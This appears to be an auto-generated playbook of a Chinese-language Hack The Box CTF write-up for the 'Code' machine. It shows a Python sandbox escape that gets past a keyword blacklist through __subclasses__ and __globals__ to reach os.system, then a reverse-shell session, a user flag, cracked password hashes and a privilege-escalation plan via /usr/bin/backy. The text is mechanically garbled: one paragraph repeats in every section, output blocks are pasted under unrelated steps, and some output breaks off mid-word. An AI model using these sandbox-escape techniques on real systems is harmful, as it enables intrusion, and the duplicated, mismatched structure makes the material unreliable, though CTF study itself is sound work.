# Code

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BC5FBE881144467`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Code/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Code/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** easy

## Description

尝试直接访问 看起来就是一个 Python 的在线编辑和运行的环境 尝试执行 import 语句 看起来有关键词黑名单检测，基本检测下来包含有 import system popen subprocess exec open read eval 尝试查看当前的环境中有哪些变量 这些变量没啥有用的信息 参考有关 Pyjail 的相关文章，决定从 str 的内置类入手 然后从globals就可以得到 os 库 得到 os 库之后，就可以执行命令了 由于 print(os.system()) 不会直接返回命令的执行结果，所以可以尝试通过 curl 和 wget 进行数据传输 那么就简单了，用 Python 写一个反连的 Python 脚本 然后将脚本传输到服务器上并执行 即可得到回连的 shell

## Concept

尝试直接访问 看起来就是一个 Python 的在线编辑和运行的环境 尝试执行 import 语句 看起来有关键词黑名单检测，基本检测下来包含有 import system popen subprocess exec open read eval 尝试查看当前的环境中有哪些变量 这些变量没啥有用的信息 参考有关 Pyjail 的相关文章，决定从 str 的内置类入手 然后从globals就可以得到 os 库 得到 os 库之后，就可以执行命令了 由于 print(os.system()) 不会直接返回命令的执行结果，所以可以尝试通过 curl 和 wget 进行数据传输 那么就简单了，用 Python 写一个反连的 Python 脚本 然后将脚本传输到服务器上并执行 即可得到回连的 shell

## Objective

Reproduce the documented solution for Code and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port 5000 Python Code Editor
- Port 5000 Python Code Editor (command 2)
- Port 5000 Python Code Editor (command 3)
- FLAG - USER

## Tools

nmap, curl, wget, netcat, python, file

## Phases

### analysis: Port 5000 Python Code Editor

尝试直接访问 看起来就是一个 Python 的在线编辑和运行的环境 尝试执行 import 语句 看起来有关键词黑名单检测，基本检测下来包含有 import system popen subprocess exec open read eval 尝试查看当前的环境中有哪些变量 这些变量没啥有用的信息 参考有关 Pyjail 的相关文章，决定从 str 的内置类入手 然后从globals就可以得到 os 库 得到 os 库之后，就可以执行命令了 由于 print(os.system()) 不会直接返回命令的执行结果，所以可以尝试通过 curl 和 wget 进行数据传输 那么就简单了，用 Python 写一个反连的 Python 脚本 然后将脚本传输到服务器上并执行 即可得到回连的 shell

```python
> print("".__class__.__base__.__subclasses__())
......

> for index,i in enumerate("".__class__.__base__.__subclasses__()):
>    if "o" + "s." in str(i):
>        print(index, i)
132 

> print("".__class__.__base__.__subclasses__()[132])
```

**Expected:** > print(dir())
['code', 'keyword', 'old_stdout', 'redirected_output']
...
┌──(randark ㉿ kali)-[~]
└─$ pwncat-cs -lp 9999
[20:23:20] Welcome to pwncat 🐈!
[20:23:41] received connection from {target_ip}:42490
[20:23:45] {target_ip}:42490: registered new host w/ db
(local) pwncat$ back
(remote) app-production@code:/home/app-production/app$ whoami
app-production

### analysis: Port 5000 Python Code Editor (command 2)

尝试直接访问 看起来就是一个 Python 的在线编辑和运行的环境 尝试执行 import 语句 看起来有关键词黑名单检测，基本检测下来包含有 import system popen subprocess exec open read eval 尝试查看当前的环境中有哪些变量 这些变量没啥有用的信息 参考有关 Pyjail 的相关文章，决定从 str 的内置类入手 然后从globals就可以得到 os 库 得到 os 库之后，就可以执行命令了 由于 print(os.system()) 不会直接返回命令的执行结果，所以可以尝试通过 curl 和 wget 进行数据传输 那么就简单了，用 Python 写一个反连的 Python 脚本 然后将脚本传输到服务器上并执行 即可得到回连的 shell

```python
> print("".__class__.__base__.__subclasses__()[132].__init__.__globals__)
{'__name__': 'os', '__doc__': "OS routines for NT or Posix depending on what system we're on.\n\nThis exports:\n - all functions from posix or nt, e.g. unlink, stat, etc.\n - os.path is either posixpath......
```

**Expected:** > print(dir())
['code', 'keyword', 'old_stdout', 'redirected_output']
...
┌──(randark ㉿ kali)-[~]
└─$ pwncat-cs -lp 9999
[20:23:20] Welcome to pwncat 🐈!
[20:23:41] received connection from {target_ip}:42490
[20:23:45] {target_ip}:42490: registered new host w/ db
(local) pwncat$ back
(remote) app-production@code:/home/app-production/app$ whoami
app-production

### analysis: Port 5000 Python Code Editor (command 3)

尝试直接访问 看起来就是一个 Python 的在线编辑和运行的环境 尝试执行 import 语句 看起来有关键词黑名单检测，基本检测下来包含有 import system popen subprocess exec open read eval 尝试查看当前的环境中有哪些变量 这些变量没啥有用的信息 参考有关 Pyjail 的相关文章，决定从 str 的内置类入手 然后从globals就可以得到 os 库 得到 os 库之后，就可以执行命令了 由于 print(os.system()) 不会直接返回命令的执行结果，所以可以尝试通过 curl 和 wget 进行数据传输 那么就简单了，用 Python 写一个反连的 Python 脚本 然后将脚本传输到服务器上并执行 即可得到回连的 shell

```python
> print("".__class__.__base__.__subclasses__()[132].__init__.__globals__["syste"+"m"])
```

**Expected:** > print(dir())
['code', 'keyword', 'old_stdout', 'redirected_output']
...
┌──(randark ㉿ kali)-[~]
└─$ pwncat-cs -lp 9999
[20:23:20] Welcome to pwncat 🐈!
[20:23:41] received connection from {target_ip}:42490
[20:23:45] {target_ip}:42490: registered new host w/ db
(local) pwncat$ back
(remote) app-production@code:/home/app-production/app$ whoami
app-production

### flag_recovery: FLAG - USER

e235e6d55c14057f3b7ccc3da6845834 ╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#users uid=1001(app-production) gid=1001(app-production) groups=1001(app-production) ╔══════════╣ All users & groups uid=0(root) gid=0(root) groups=0(root) uid=1000(martin) gid=1000(martin) groups=1000(martin) ...... ╔══════════╣ Modified interesting files in the last 5mins (limit 100) /home/app-production/.gnupg/trustdb.gpg /home/app-production/.gnupg/pubring.kbx /home/app-production/app/reverse-s

Documented artifact:
尝试查询哈希

|               Hash               |     Plaintext      |
| :------------------------------: | :----------------: |
| 759b74ce43947f5f4c91aeddc3e5bad3 |    development     |
| 3de6f30c4a09c27fc71932bfc68474be | nafeelswordsmaster |

那么就可以得到 martin 用户的权限

**Expected:** ## 提权至 martin

上传 `linpeas.sh` 之后分析结果
...
发现一个数据库文件
...
将其下载下来读取
...
## 提权至 root

分析当前用户的 sudo 可执行文件
...
查看脚本的内容
...
转换为 base64 之后准备攻击

### flag_recovery: FLAG - USER (command 2)

e235e6d55c14057f3b7ccc3da6845834 ╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#users uid=1001(app-production) gid=1001(app-production) groups=1001(app-production) ╔══════════╣ All users & groups uid=0(root) gid=0(root) groups=0(root) uid=1000(martin) gid=1000(martin) groups=1000(martin) ...... ╔══════════╣ Modified interesting files in the last 5mins (limit 100) /home/app-production/.gnupg/trustdb.gpg /home/app-production/.gnupg/pubring.kbx /home/app-production/app/reverse-s

Documented artifact:
经过核对，程序 `/usr/bin/backy` 是 [vdbsh/backy: tiny multiprocessing utility for file backups](https://github.com/vdbsh/backy)

那么也就是尝试使用 `/usr/bin/backy` 构造任意文件读取

尝试使用条件竞争绕过脚本中关于路径穿越的安全限制

准备一份恶意的 json 并转换为 json

**Expected:** ## 提权至 martin

上传 `linpeas.sh` 之后分析结果
...
发现一个数据库文件
...
将其下载下来读取
...
## 提权至 root

分析当前用户的 sudo 可执行文件
...
查看脚本的内容
...
转换为 base64 之后准备攻击

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Code/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Code/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
